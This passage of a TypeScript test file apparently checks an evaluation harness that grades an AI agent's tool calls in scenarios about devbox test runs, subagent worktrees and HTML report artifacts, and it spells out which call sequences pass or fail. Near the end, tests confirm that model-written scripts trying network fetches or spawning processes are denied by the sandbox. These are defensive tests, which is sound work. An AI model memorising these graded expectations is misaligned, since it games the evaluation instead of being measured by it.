    return judge(scenario.expect, { leadIns, call: undefined, text: "(stopped)", roundsOut: true }, offered);
};
/** One call's stand-in answer; calls with the same `run` share its sandbox (its scratch files), as one run's do. */
const says = (id: string, name: string, args: Record<string, unknown>, run: RunState = {}) => leadIn(call(name, args), files, stubsFor(SCENARIOS.find((each) => each.id === id)!), run);

test("PP-601: the four adoption scenarios stand in the project a look finds, with room for 4 to 6 rounds of looks (artifact-card one more, for its write)", () => {
    for (const id of ["subagent-step-eta", "subagent-worktree-same-file", "artifact-inline", "artifact-card"]) {
        const rounds = SCENARIOS.find((each) => each.id === id)!.rounds ?? 3;

        const most = id === "artifact-card" ? 10 : 6;

        assert.ok(rounds >= 4 && rounds <= most, `${id}: ${rounds} rounds`);
    }

    // The looks of the 2026-12-06 combo eval, each answered as the project would.
    const ssp = (name: string, command: string) => says("subagent-step-eta", name, { machine: "devbox", command }) ?? "";

    assert.match(ssp("machine_run", "cd ~/work/ssp && pwd && git status --short | head -20 && git log --oneline -3 && ls"), /^\/home\/ubuntu\/work\/ssp\na41c9e2 [^]*package\.json/);
    assert.match(ssp("machine_run", "cd ~/work/ssp && ls && cat package.json && git status --short | head -20"), /"test": "node --test/);
    assert.match(ssp("bash", "pi-ssh devbox 'cd ~/work/ssp && git status && uptime'"), /On branch main[^]*load average/);
    assert.match(ssp("bash", "pi-ssh devbox 'cd ~/work/ssp && npm ci'"), /added 214 packages/);
    assert.match(says("subagent-step-eta", "read", { path: "/home/ubuntu/work/ssp/README.md" }) ?? "", /40 minutes/);
    assert.match(says("subagent-step-eta", "read", { path: "/home/ubuntu/work/ssp/nope.ts" }) ?? "", /^ENOENT/);
    assert.match(ssp("bash", "cd ~/work/ssp && rg -n 'total\\(' src test"), /src\/invoice\.ts:3:export function total/);
    assert.match(says("subagent-step-eta", "tool_search", { query: "machines list devbox" }) ?? "", /offered already/);
    assert.match(
        says("subagent-step-eta", "codemode", { code: 'const r = await tools.machine_run({ machine: "devbox", command: "cd ~/work/ssp && git log --oneline -3" });' }) ?? "",
        /^\$ cd ~\/work\/ssp && git log --oneline -3\na41c9e2/,
    );

    const signup = (command: string) => says("artifact-inline", "bash", { command }) ?? "";

    assert.match(signup("ls -la; fd -e html -e css -e jsx -e tsx -e vue . 2>/dev/null | head -30"), /src\/pages\/SignUp\.jsx[^]*src\/styles\/buttons\.css/);
    assert.match(signup(`ls -la && rg -il "sign.?up|signup|register" --max-depth 4 -g '!node_modules' . 2>/dev/null | head`), /src\/pages\/SignUp\.jsx/);
    assert.match(signup("cat src/styles/tokens.css src/styles/buttons.css"), /--brand: #2f6fed[^]*\.btn-primary/);
    assert.match(says("artifact-inline", "read", { path: "/tmp/x/work/src/pages/SignUp.jsx" }) ?? "", /<button type="submit" className="btn btn-primary">/);

    const sales = (command: string) => says("artifact-card", "bash", { command }) ?? "";

    assert.equal(sales("find . -maxdepth 3 -type f \\( -iname '*sales*' -o -iname '*q3*' -o -iname '*.csv' \\) | head"), "./data/q3-2026-sales.csv\n./data/q3-2026-targets.csv");
    assert.match(sales("head -3 data/q3-2026-sales.csv && wc -l data/*.csv"), /^month,region,plan,units,revenue_usd\n2026-07,North,Basic,492,14268\n2026-07,North,Pro,192,19008\n\n37 data\/q3-2026-sales\.csv\n5 data\/q3-2026-targets\.csv$/);
    assert.equal(sales("python3 - <<'EOF'\nimport csv\nrows = list(csv.DictReader(open('data/q3-2026-sales.csv')))\nprint(len(rows), sum(int(r['revenue_usd']) for r in rows))\nEOF"), "36 447854");
});

test("PP-601 (eval-601): codemode looks however written, for loops, and scripts that compute are answered; edits, tests and builds stay the call checked", () => {
    const W = "/tmp/tmp.JMSF6DTTC8/tmp/pi-pocket-test-LoRIYS/work";
    const inline = (name: string, args: Record<string, unknown>) => says("artifact-inline", name, args);
    const code = (text: string) => inline("codemode", { code: text });

    // The five codemode looks that failed artifact-inline on eval-601, as their starts show them.
    assert.match(code(`const r = await tools.bash({command: "cd ${W} && for f in src/pages/SignUp.jsx src/styles/*.css; do echo \\"=== $f ===\\"; cat \\"$f\\"; done"});\nreturn r.output;`) ?? "", /=== src\/pages\/SignUp\.jsx ===\n[^]*btn-primary[^]*=== src\/styles\/buttons\.css ===\n\.btn \{[^]*=== src\/styles\/tokens\.css ===\n:root/);
    assert.match(code(`const fs=["src/pages/SignUp.jsx","src/styles/buttons.css","src/styles/signup.css","src/styles/tokens.css"];\nconst out=[];\nfor (const f of fs) out.push(await tools.read({path: \`${W}/\${f}\`}));\nreturn out.join("\\n");`) ?? "", /== src\/styles\/tokens\.css ==\n:root \{\n    --brand: #2f6fed/);
    assert.match(code(`const r = await Promise.all(["src/pages/SignUp.jsx","src/styles/signup.css","package.json"].map(p=>tools.read({path:"${W}/"+p})));\nreturn r.join('\\n---\\n');`) ?? "", /== src\/styles\/signup\.css ==[^]*== package\.json ==\n\{\n  "name": "acme-web"/);
    assert.match(code("// the form's buttons\nconst r = await tools.bash({command: 'cat src/styles/tokens.css'});") ?? "", /--brand: #2f6fed/, "an apostrophe in a comment");
    assert.match(code('const r = await tools.bash({ command: "docker ps" });') ?? "", /\$ docker ps\n\(no output\)/, "a look the stand-in cannot answer prints nothing");
    assert.equal(code(`await tools.bash({command: "cd ${W} && npm run build"});`), undefined);
    assert.equal(code('await tools.bash({command: "cat src/styles/tokens.css"}); await tools.write({path: "x.html", content: "<b>"});'), undefined);
    assert.equal(code('await tools.bash({command: "git add -A && git commit -m x"});'), undefined);
    assert.equal(says("subagent-step-eta", "codemode", { code: 'await tools.machine_run({ machine: "devbox", command: "cd ~/work/ssp && npm test" });' }), undefined);

    // Loops and braces in bash.
    assert.equal(inline("bash", { command: "for f in $(ls src/styles); do echo $f; done" }), "buttons.css\nsignup.css\ntokens.css");
    assert.match(inline("bash", { command: "cat src/styles/{tokens,buttons}.css" }) ?? "", /--brand[^]*\.btn-primary/);
    assert.equal(inline("bash", { command: "cat > src/styles/new.css <<'EOF'\n.a{}\nEOF" }), undefined, "a write into the project is an edit");
    assert.equal(inline("bash", { command: "echo '.a{}' >> src/styles/buttons.css" }), undefined);

    // Scripts over the sales data, run for real (PP-602): a heredoc into /tmp and node on it, its output file read back
    // in the same run, node -e with arrows, awk.
    const run = {};
    const sales = (command: string) => says("artifact-card", "bash", { command }, run) ?? "";

    assert.equal(
        sales("tail -2 data/q3-2026-sales.csv; cat > /tmp/agg.js <<'EOF'\nconst fs=require('fs');const L=fs.readFileSync('data/q3-2026-sales.csv','utf8');\nconsole.log('rows', L.trim().split('\\n').length - 1);\nEOF\nnode /tmp/agg.js"),
        "2026-09,West,Pro,116,11484\n2026-09,West,Enterprise,7,8400\n\nrows 36",
    );
    assert.equal(sales("node /tmp/agg.js > /tmp/agg.json && cat /tmp/agg.json"), "rows 36");
    assert.equal(sales(`node -e 'const r=require("fs").readFileSync("data/q3-2026-sales.csv","utf8").split("\\n").map(l=>l.split(","));console.log(r.length)'`), "38");
    assert.equal(sales("awk -F, 'NR>1{s[$2]+=$5} END{for(k in s) print k, s[k]}' data/q3-2026-sales.csv | sort"), "East 123007\nNorth 146674\nSouth 98140\nWest 80033");

    // The devbox: a scratch file and command -v are looks; the tests, a project script, a job left running are not.
    const ssp = (command: string) => says("subagent-step-eta", "machine_run", { machine: "devbox", cwd: "~/work/ssp", command });

    assert.match(ssp("git log --oneline -1; node --version; ls node_modules 2>&1 | head -5; command -v npm") ?? "", /a41c9e2[^]*v22\.12\.0[^]*\/usr\/bin\/npm$/);
    assert.equal(ssp("cd ~/work/ssp && node --version && mkdir -p /tmp/ssp-test && nohup npm test > /tmp/ssp-test/log 2>&1 &"), undefined);
    assert.equal(ssp("git log -1 --format=%H > /tmp/ssp-test.commit && nohup sh -c 'npm test > /tmp/l 2>&1' &"), undefined);
    assert.equal(ssp("node --test test/unit"), undefined);
    assert.equal(ssp("node scripts/migrate-check.ts"), undefined);
    assert.equal(ssp("npm test > /tmp/t.log 2>&1"), undefined);
});

test("PP-601: subagent-step-eta passes when the first long phase starts with subagent_step and its eta, after looks; a test run before it fails", () => {
    const looks = [
        [call("bash", { command: "ls ~/work/ssp" }), call("wiki_query", { query: "ssp tests devbox" })],
        [call("machine_run", { machine: "devbox", command: "cd ~/work/ssp && git status --short && cat package.json" })],
        [call("read", { path: "/home/ubuntu/work/ssp/README.md" }), call("bash", { command: "pi-ssh devbox 'cd ~/work/ssp && npm ci'" })],
    ];
    const step = call("subagent_step", { message: "Running the whole SSP test suite on the devbox", eta: 45 });
    const tests = call("machine_run", { machine: "devbox", command: "cd ~/work/ssp && npm test 2>&1 | tail -80" });

    assert.equal(play("subagent-step-eta", [...looks, [step, tests]]).pass, true);
    assert.equal(play("subagent-step-eta", [[step]]).pass, true, "at once, before any look");
    assert.match(play("subagent-step-eta", [...looks, [call("subagent_step", { message: "Running the tests" })]]).why, /subagent_step\.eta is undefined/);
    assert.match(play("subagent-step-eta", [...looks, [call("subagent_step", { message: "Running the tests", eta: 0 })]]).why, /subagent_step\.eta is 0/);
    assert.match(play("subagent-step-eta", [...looks, [tests, step]]).why, /called machine_run .*npm test.*expected subagent_step or codemode/);
    assert.match(play("subagent-step-eta", [[call("bash", { command: "pi-ssh devbox 'cd ~/work/ssp && nohup npm test > /tmp/ssp-test.log 2>&1 &'" })]]).why, /called bash/);
    assert.match(play("subagent-step-eta", [...looks, ...looks, ...looks]).why, /answered without a tool/, "looks alone run out of rounds");

    const script = (code: string) => play("subagent-step-eta", [...looks, [call("codemode", { code })]]);

    assert.equal(script('await tools.subagent_step({ message: "Test suite on the devbox", eta: 40 });\nreturn await tools.machine_run({ machine: "devbox", command: "cd ~/work/ssp && npm test" });').pass, true);
    assert.equal(script('const r = await tools.machine_run({ machine: "devbox", command: "cd ~/work/ssp && npm test" });\nawait tools.subagent_step({ message: "Fixing", eta: 20 });').pass, false, "the tests ran first");
    assert.equal(script('await tools.subagent_step({ message: "Test suite" });').pass, false, "no eta");
});

test("PP-601: subagent-worktree-same-file passes a spawn with worktree: true after reading the repository; a spawn without it or a worktree by hand fails", () => {
    const offered: Offered = (tool, parameter) => tool === "subagent" && parameter === "worktree";
    const looks = [
        [call("bash", { command: "cd ~/work/ssp && git status && git log --oneline -5" }), call("subagent", { action: "list" })],
        [call("read", { path: "/home/u/work/ssp/src/invoice.ts" })],
        [call("bash", { command: "cd ~/work/ssp && rg -n 'total\\(' src test && git worktree list" })],
    ];
    const spawn = (more: Record<string, unknown>) => call("subagent", { action: "spawn", name: "rounding", cwd: "~/work/ssp", message: "Fix the rounding bug in src/invoice.ts.", ...more });

    assert.equal(play("subagent-worktree-same-file", [...looks, [spawn({ worktree: true }), spawn({ worktree: true, name: "rename" })]], offered).pass, true);
    assert.match(play("subagent-worktree-same-file", [...looks, [spawn({})]], offered).why, /subagent\.worktree is undefined, expected true/);
    assert.equal(play("subagent-worktree-same-file", [...looks, [spawn({})]]).pass, true, "a tree whose subagent has no worktree yet");
    assert.match(play("subagent-worktree-same-file", [...looks, [call("bash", { command: "cd ~/work/ssp && git worktree add ../ssp-rounding -b fix/rounding" })]], offered).why, /called bash .*git worktree add/);
    assert.equal(play("subagent-worktree-same-file", [[call("codemode", { code: 'await Promise.all([tools.subagent({ action: "spawn", name: "a", worktree: true, message: "x" })])' })]], offered).pass, true);
    assert.equal(play("subagent-worktree-same-file", [[call("codemode", { code: 'await tools.subagent({ action: "spawn", name: "a", message: "x" })' })]], offered).pass, false);
});

test("PP-601: artifact-inline wants inline: true and the theme's var(--…) anywhere; artifact-card a long report not inline", () => {
    const offered: Offered = (tool, parameter) => tool === "artifact" && parameter === "inline";
    const looks = [[call("bash", { command: "ls -la; fd -e jsx -e css . | head" })], [call("read", { path: "src/pages/SignUp.jsx" }), call("read", { path: "src/styles/buttons.css" })]];
    const inline = (args: Record<string, unknown>) => play("artifact-inline", [...looks, [call("artifact", { id: "button-styles", title: "Button styles", ...args })]], offered);
    // var(--…) only in the style sheet, none in a button's own markup: it passes now (before PP-601 it had to follow a <button>).
    const themed = '<style>.a{background:var(--primary);color:var(--primary-foreground)}</style><div class="row"><button class="a">Create account</button></div>';

    assert.equal(inline({ inline: true, content: themed }).pass, true);
    assert.equal(inline({ inline: true, content: '<div style="border:1px solid var(--border)"></div><button>Go</button>' }).pass, true);
    assert.match(inline({ content: themed }).why, /artifact\.inline is undefined, expected true/);
    assert.match(inline({ inline: false, content: themed }).why, /artifact\.inline is false/);
    assert.match(inline({ inline: true, content: '<button style="background:#2f6fed">Go</button>' }).why, /artifact\.content .*expected to match/);
    assert.match(play("artifact-inline", [...looks, [call("openui_guide")]], offered).why, /called openui_guide/);

    const report = (args: Record<string, unknown>) =>
        play("artifact-card", [[call("bash", { command: "find . -name '*.csv'" })], [call("read", { path: "data/q3-2026-sales.csv" }), call("bash", { command: "python3 /tmp/summarise.py" })], [call("artifact", { id: "q3", title: "Q3 sales", content: "<h1>Q3</h1>", ...args })]], offered);

    assert.equal(report({}).pass, true);
    assert.equal(report({ inline: false }).pass, true);
    assert.match(report({ inline: true }).why, /called artifact .*which it must not/);
    assert.match(play("artifact-card", [[call("write", { path: "q3-report.html", content: "<h1>Q3</h1>" })]], offered).why, /called write/);
});

test("PP-601 (owner's call): artifact-card takes writing the page into reports/ first as a lead-in; the artifact must still follow, not inline", () => {
    const offered: Offered = (tool, parameter) => tool === "artifact" && parameter === "inline";
    const looks = [[call("bash", { command: "ls; ls data reports" })], [call("read", { path: "data/q3-2026-sales.csv" }), call("bash", { command: "node -e 'console.log(1)'" })]];
    const write = (path: string) => call("write", { path, content: "<!doctype html><h1>Q3 2026</h1>" });
    const artifact = (more: Record<string, unknown> = {}) => call("artifact", { id: "q3-2026", title: "Q3 2026 sales", content: "<!doctype html><h1>Q3 2026</h1>", ...more });

    // Passes: the page in reports/ (relative, ./, ~/work/sales, the root), then the artifact, as a card.
    for (const path of ["reports/q3-2026.html", "./reports/q3-2026.html", "~/work/sales/reports/q3-2026.html", "/home/u/work/sales/reports/q3-2026.htm"]) {
        assert.equal(play("artifact-card", [...looks, [write(path)], [artifact()]], offered).pass, true, path);
    }

    assert.equal(play("artifact-card", [...looks, [write("reports/q3-2026.html"), artifact({ inline: false })]], offered).pass, true, "in one reply");
    // Fails: written, then an answer with no artifact; or the artifact inline.
    assert.match(play("artifact-card", [...looks, [write("reports/q3-2026.html")], []], offered).why, /answer/);
    assert.match(play("artifact-card", [...looks, [write("reports/q3-2026.html")], [artifact({ inline: true })]], offered).why, /called artifact .*which it must not/);
    // Fails: a page written anywhere else (outside reports/, not HTML, another project's reports/) is the call checked.
    for (const path of ["q3-report.html", "reports/q3-2026.md", "reports/q3/index.html", "/tmp/reports/q3.html", "~/work/other/reports/q3.html"]) {
        assert.match(play("artifact-card", [...looks, [write(path)], [artifact()]], offered).why, /called write/, path);
    }

    // Room for it: six rounds of looks before, as before, the write, and working on the page (PP-605).
    assert.equal(SCENARIOS.find((each) => each.id === "artifact-card")!.rounds, 10);
});

test("PP-605 (owner's call): artifact-card checks that a long report never goes inline; still working on the page when the rounds end passes", () => {
    const offered: Offered = (tool, parameter) => tool === "artifact" && parameter === "inline";
    const page = "<!doctype html><html><body><h1>Q3 2026</h1></body></html>";
    const look = [call("bash", { command: "head -5 data/q3-2026-sales.csv" })];
    const write = [call("write", { path: "reports/q3-2026.html", content: page })];
    const shot = [call("screenshot", { path: "reports/q3-2026.html" })];
    // eval-605 #3: bash … write → edit → screenshot → screenshot → bash, then out of rounds.
    const busy = [look, look, look, look, look, look, write, shot, shot, look, look, look, look];

    assert.equal(SCENARIOS.find((each) => each.id === "artifact-card")!.expect.roundsOut, "pass");
    assert.equal(play("artifact-card", busy, offered).pass, true, "out of rounds, still working, nothing inline");
    assert.match(play("artifact-card", [look, write, shot, [call("artifact", { id: "q3", title: "Q3", content: page, inline: true })]], offered).why, /which it must not/, "inline fails");
    assert.match(play("artifact-card", [look, write, []], offered).why, /answered without a tool/, "an answer with no artifact fails");
    // Elsewhere running out of rounds still fails.
    assert.equal(judge({ tool: ["artifact"] }, { leadIns: [], call: undefined, text: "(stopped)", roundsOut: true }, offered).pass, false);
});

test("PP-605 (eval-602b): after writing the report into reports/, a screenshot, redline, edit, read or look at it, or a generator script in scripts/ run with node, is a lead-in; the artifact still decides", () => {
    const offered: Offered = (tool, parameter) => tool === "artifact" && parameter === "inline";
    const page = '<!doctype html>\n<html><body>\n<h1>Q3 2026</h1>\n<p>Enterprise moves in steps of $1,200, so few deals swing it.</p>\n<p>which covered less than half of the $16,827 gap</p>\n</body></html>\n';
    // The looks of eval-602b's runs: bash → wiki_query → bash → bash → bash → read.
    const looks = [
        [call("bash", { command: "ls -la; find . -name '*.csv'" }), call("wiki_query", { query: "q3 sales report" })],
        [call("bash", { command: "head -5 data/q3-2026-sales.csv; wc -l data/*.csv" })],
        [call("bash", { command: "ls reports scripts 2>&1" })],
        [call("bash", { command: "awk -F, 'NR>1{s[$2]+=$5} END{for(k in s) print k, s[k]}' data/q3-2026-sales.csv | sort" })],
        [call("read", { path: "reports/q2-2026.md" })],
    ];
    const write = (path: string, content = page) => call("write", { path, content });
    const shot = (path: string, more: Record<string, unknown> = {}) => call("screenshot", { path, ...more });
    const edit = (path: string, oldText: string, newText: string) => call("edit", { path, edits: [{ oldText, newText }] });
    const artifact = (more: Record<string, unknown> = {}) => call("artifact", { id: "q3-2026", title: "Q3 2026 sales", content: page, ...more });
    const card = (replies: Call[][]) => play("artifact-card", replies, offered);

    // #5 #6: write, then a screenshot of the page; #9 the same with settle.
    assert.equal(card([...looks, [write("reports/q3-2026.html")], [shot("reports/q3-2026.html")], [artifact()]]).pass, true, "#5 #6");
    assert.equal(card([...looks, [write("reports/q3-2026-report.html")], [shot("reports/q3-2026-report.html", { settle: 2.5 })], [artifact()]]).pass, true, "#9");
    // #8: write, then an edit and a screenshot in one reply; #10: write, then an edit.
    assert.equal(card([...looks, [write("reports/q3-2026-report.html")], [edit("reports/q3-2026-report.html", "in steps of $1,200", "in steps of $1,200 a seat"), shot("reports/q3-2026-report.html")], [artifact()]]).pass, true, "#8");
    assert.equal(card([...looks, [write("reports/q3-2026-report.html")], [edit("reports/q3-2026-report.html", "less than half of the $16,827", "about half of the $16,827")], [artifact({ inline: false })]]).pass, true, "#10");
    // Read back, written again, looked at in bash, redlined, by the project's path or the work folder's.
    const W = "/tmp/tmp.9UwpLK9KQ4/tmp/pi-pocket-test-JIFKXS/work";

    assert.equal(
        card([
            ...looks,
            [write(`${W}/reports/q3-2026.html`)],
            [call("read", { path: "reports/q3-2026.html" }), call("bash", { command: "ls -la reports/ && wc -c reports/q3-2026.html && grep -c '<p>' reports/q3-2026.html" })],
            [call("redline", { path: "/home/u/work/sales/reports/q3-2026.html" }), write("reports/q3-2026.html", `${page}<!-- v2 -->`)],
            [shot(`file://${W}/reports/q3-2026.html`, { widths: [390] })],
            [artifact()],
        ]).pass,
        true,
        "read, bash, redline, write again, a file:// screenshot",
    );

    // #2: a generator written into scripts/ and run with node; it writes the page, which is then there to look at.
    const generator =
        'import { readFileSync, writeFileSync, mkdirSync } from "node:fs";\nimport { join } from "node:path";\nconst root = join(import.meta.dirname, "..");\nconst rows = readFileSync(join(root, "data/q3-2026-sales.csv"), "utf8").trim().split("\\n").slice(1).map((l) => l.split(","));\nconst total = rows.reduce((s, r) => s + Number(r[4]), 0);\nmkdirSync(join(root, "reports"), { recursive: true });\nwriteFileSync(join(root, "reports/q3-2026.html"), `<!doctype html><h1>Q3 2026</h1><p>Revenue ${total}</p>`);\nconsole.log("wrote reports/q3-2026.html", total);\n';

    assert.equal(
        card([
            ...looks,
            [write("scripts/build-q3-report.mjs", generator)],
            [call("bash", { command: "node scripts/build-q3-report.mjs && ls reports" }), call("read", { path: "reports/q3-2026.html" })],
            [shot("reports/q3-2026.html")],
            [artifact()],
        ]).pass,
        true,
        "#2",
    );

    // Fails: an inline artifact, an answer with no artifact; and working on a page it did not write, or a script it did
    // not write, is the call checked. Rounds run out while working on the page pass (the owner's call, PP-605).
    assert.match(card([...looks, [write("reports/q3-2026.html")], [shot("reports/q3-2026.html")], [artifact({ inline: true })]]).why, /called artifact .*which it must not/);
    assert.match(card([...looks, [write("reports/q3-2026.html")], [shot("reports/q3-2026.html")], []]).why, /answered without a tool/);
    assert.equal(card([...looks, [write("reports/q3-2026.html")], ...Array.from({ length: 5 }, () => [shot("reports/q3-2026.html")])]).pass, true, "rounds run out");
    assert.match(card([...looks, [shot("reports/q3-2026.html")]]).why, /called screenshot/, "a page not written yet");
    assert.match(card([...looks, [write("reports/q3-2026.html")], [shot("reports/q2-2026.md")]]).why, /called screenshot/, "another file");
    assert.match(card([...looks, [write("reports/q3-2026.html")], [call("screenshot", { url: "https://example.com/q3" })]]).why, /called screenshot/);
    assert.match(card([...looks, [write("reports/q3-2026.html")], [edit("data/q3-2026-sales.csv", "North", "Nord")]]).why, /called edit/);
    assert.match(card([...looks, [call("bash", { command: "node scripts/build-q3-report.mjs" })]]).why, /called bash/, "a script it did not write");
    assert.match(card([...looks, [write("scripts/build-q3-report.mjs", generator)], [call("bash", { command: "npm run build" })]]).why, /called bash/);
    assert.match(card([...looks, [write("scripts/build/q3.mjs", generator)]]).why, /called write/, "not a script of scripts/ itself");
});

test("PP-605: the stand-ins for working on the written page answer as the tools do", () => {
    const run = {};
    const card = (name: string, args: Record<string, unknown>) => says("artifact-card", name, args, run);
    const page = "<!doctype html>\n<h1>Q3 2026</h1>\n<p>North 146,674</p>\n<p>South 98,140</p>\n";

    card("write", { path: "reports/q3.html", content: page });

    // screenshot: the clean layout check, in the words of describeLayout, at each width asked.
    const shot = card("screenshot", { path: "reports/q3.html" }) ?? "";
    const clean = /nothing spills out of its box or its parent, the page is no wider than the screen, and no text is cut, covered, too small or too faint; tap targets and sizes are in order\./;

    assert.match(shot, /^reports\/q3\.html, as the phone renders it: 390×\d+, 1280×\d+, 1920×\d+ \(CSS pixels\)\.\nLayout check at 390 px \(3 elements\): /);
    assert.equal(shot.match(new RegExp(clean.source, "g"))?.length, 3);
    assert.match(readFileSync(new URL("../src/server/layout-check.ts", import.meta.url), "utf8"), clean, "the app's own words");
    assert.match(card("screenshot", { path: "reports/q3.html", widths: [1280] }) ?? "", /^reports\/q3\.html, as the phone renders it: 1280×\d+ \(CSS pixels\)\.\nLayout check at 1280 px/);
    assert.match(card("redline", { path: "reports/q3.html" }) ?? "", /^reports\/q3\.html, measured and pictured at 390×\d+ CSS px\./);

    // edit: made on the kept page, seen by read and bash; the tool's errors in its words.
    assert.equal(card("edit", { path: "reports/q3.html", edits: [{ oldText: "North 146,674", newText: "North $146,674" }, { oldText: "South 98,140", newText: "South $98,140" }] }), "Successfully replaced 2 block(s) in reports/q3.html.");
    assert.match(card("read", { path: "reports/q3.html" }) ?? "", /North \$146,674<\/p>\n<p>South \$98,140/);
    assert.equal(card("bash", { command: "grep -c '\\$' reports/q3.html" }), "2");
    assert.equal(card("edit", { path: "reports/q3.html", edits: '[{"oldText":"Q3 2026","newText":"Q3 2026 sales"}]' }), "Successfully replaced 1 block(s) in reports/q3.html.", "edits as JSON text");
    assert.equal(card("edit", { path: "reports/q3.html", edits: [{ oldText: "East", newText: "x" }] }), "Could not find the exact text in reports/q3.html. The old text must match exactly including all whitespace and newlines.");
    assert.equal(card("edit", { path: "reports/q3.html", edits: [{ oldText: "<p>", newText: "<p> " }] }), "Found 2 occurrences of the text in reports/q3.html. The text must be unique. Please provide more context to make it unique.");
    assert.match(card("edit", { path: "reports/q3.html", edits: [{ oldText: "North", newText: "N" }, { oldText: "Nowhere", newText: "x" }] }) ?? "", /^Could not find edits\[1\]/);
    assert.match(card("read", { path: "reports/q3.html" }) ?? "", /<h1>Q3 2026 sales<\/h1>[^]*North \$146,674/, "a failed edit changes nothing");

    // Opening it in a browser from bash: the phone's shell has none.
    assert.equal(card("bash", { command: "xdg-open reports/q3.html" }), "bash: line 1: xdg-open: command not found\n\nCommand exited with code 127");

    // A generator: run with node or python, it writes reports/ (by itself or by a redirect), and nothing else of the
    // project; its pages are kept for the run's later looks.
    card("write", { path: "scripts/build.mjs", content: 'import { writeFileSync } from "node:fs";\nwriteFileSync("reports/gen.html", "<h1>made</h1>");\nconsole.log("ok");\n' });
    assert.equal(card("bash", { command: "cd ~/work/sales && node scripts/build.mjs" }), "ok");
    assert.equal(card("read", { path: "reports/gen.html" }), "<h1>made</h1>");
    assert.match(card("screenshot", { path: "reports/gen.html" }) ?? "", /Layout check at 390 px \(1 elements\)/);
    card("write", { path: "/home/u/work/sales/scripts/print.py", content: "print('<h1>py</h1>')\n" });
    assert.equal(card("bash", { command: "python3 scripts/print.py > reports/py.html && cat reports/py.html" }), "<h1>py</h1>");
    assert.equal(card("read", { path: "reports/py.html" }), "<h1>py</h1>\n");
    card("write", { path: "scripts/bad.py", content: "open('data/q3-2026-sales.csv', 'w').write('x')\n" });
    assert.match(card("bash", { command: "python3 scripts/bad.py" }) ?? "", /PermissionError: writing data\/q3-2026-sales\.csv is off in this sandbox/);
    card("write", { path: "scripts/bad.mjs", content: 'import { writeFileSync } from "node:fs";\nwriteFileSync("data/q3-2026-sales.csv", "x");\n' });
    assert.match(card("bash", { command: "node scripts/bad.mjs" }) ?? "", /ERR_ACCESS_DENIED/);
    assert.match(card("bash", { command: "head -2 data/q3-2026-sales.csv" }) ?? "", /^month,region/, "the data as it was");
    assert.equal(card("bash", { command: "node scripts/build.mjs > data/out.csv" }), undefined, "a redirect into the project outside reports/");

    // The sandbox's PATH leaves mise's shims out: under its HOME they print mise's error instead of running python3.
    const path = process.env.PATH;

    try {
        process.env.PATH = `/home/x/.local/share/mise/shims:${path}`;
        const seen = says("artifact-card", "bash", { command: "echo $PATH > /tmp/path.txt && cat /tmp/path.txt" }, {}) ?? "";

        assert.match(seen, /\/bin/);
        assert.doesNotMatch(seen, /mise\/shims/);
    } finally {
        process.env.PATH = path;
    }

    // Another run has none of it.
    assert.equal(says("artifact-card", "screenshot", { path: "reports/q3.html" }, {}), undefined);
    assert.equal(says("artifact-card", "edit", { path: "reports/q3.html", edits: [{ oldText: "a", newText: "b" }] }, {}), undefined);
    assert.equal(says("artifact-card", "bash", { command: "node scripts/build.mjs" }, {}), undefined);
});

test("PP-602: artifact-card runs the model's own script for real on a copy of the CSV, in a /tmp folder of its own, and prints what that script prints", () => {
    const run = {};
    const sales = (command: string, state: RunState = run) => says("artifact-card", "bash", { command }, state) ?? "";
    // eval-601b's artifact-card #1, whole: a folder in /tmp, the script written there by a heredoc, node on it.
    const script =
        'const fs=require("fs");\nconst rows=fs.readFileSync("data/q3-2026-sales.csv","utf8").trim().split("\\n").slice(1).map(l=>l.split(","));\nconst by={};\nfor(const [m,r,p,u,v] of rows){by[r]=(by[r]||0)+Number(v);}\nconsole.log(JSON.stringify({total:rows.reduce((s,x)=>s+Number(x[4]),0),by}));\nfs.writeFileSync("/tmp/q3/out.json",JSON.stringify(by));';

    assert.equal(
        sales(`type node; mkdir -p /tmp/q3 && cat > /tmp/q3/c.js <<'EOF'\n${script}\nEOF\nnode /tmp/q3/c.js`),
        'node is /usr/bin/node\n{"total":447854,"by":{"North":146674,"South":98140,"East":123007,"West":80033}}',
    );
    // Later calls of the same run see its scratch files; another run does not.
    assert.equal(sales("cat /tmp/q3/out.json"), '{"North":146674,"South":98140,"East":123007,"West":80033}');
    assert.equal(sales("ls /tmp/q3"), "c.js\nout.json");
    assert.match(sales("node /tmp/q3/c.js", {}), /Cannot find module '\/tmp\/q3\/c\.js'[^]*Command exited with code 1$/);
    assert.match(sales("cat /tmp/q3/out.json", {}), /^cat: \/tmp\/q3\/out\.json: No such file or directory\n\nCommand exited with code 1$/);

    // Its other ways: python3 by heredoc with the working folder the model was given, ~/work/sales and the project's
    // path, $TMPDIR, a pipeline of text tools; errors name the paths as the model wrote them.
    const W = "/tmp/tmp.9UwpLK9KQ4/tmp/pi-pocket-test-JIFKXS/work";

    assert.equal(
        sales(`cd ${W} && python3 - <<'EOF'\nimport csv, collections\nby = collections.Counter()\nfor r in csv.DictReader(open('${W}/data/q3-2026-sales.csv')):\n    by[r['month']] += int(r['revenue_usd'])\nfor m, v in sorted(by.items()): print(f'{m}\\t{v:,}')\nEOF`),
        "2026-07\t140,829\n2026-08\t149,403\n2026-09\t157,622",
    );
    assert.equal(sales("python3 -c \"import csv; print(sum(int(r['units']) for r in csv.DictReader(open('/home/u/work/sales/data/q3-2026-sales.csv'))))\""), "6721");
    assert.equal(sales("cut -d, -f3,5 ~/work/sales/data/q3-2026-sales.csv | tail -n +2 | awk -F, '{s[$1]+=$2} END{for(k in s) print k\",\"s[k]}' | sort -t, -k2 -n"), "Enterprise,126000\nBasic,138011\nPro,183843");
    assert.equal(sales('node -e \'require("fs").writeFileSync(process.env.TMPDIR + "/t.txt", "ok")\' && cat $TMPDIR/t.txt'), "ok");
    assert.equal(sales(`cd ${W} && python3 -c "open('nope.csv')"`).split("\n").at(-3), `FileNotFoundError: [Errno 2] No such file or directory: 'nope.csv'`);
    assert.doesNotMatch(sales(`cd ${W} && node -e 'require("fs").readFileSync("${W}/nope.csv")'`), /pi-eval-sandbox/);
    assert.match(sales(`cd ${W} && node -e 'require("fs").readFileSync("${W}/nope.csv")'`), new RegExp(`ENOENT: no such file or directory, open '${W}/nope\\.csv'`));

    // The sandbox: no network, no processes, no writes outside its /tmp, for node and python alike.
    assert.match(sales(`node -e 'fetch("http://example.com").then(()=>console.log("reached"),e=>console.log(e.cause?.code ?? e.message))'`), /^ERR_ACCESS_DENIED$/);
    assert.match(sales(`node -e 'require("child_process").execSync("id")'`), /ERR_ACCESS_DENIED/);
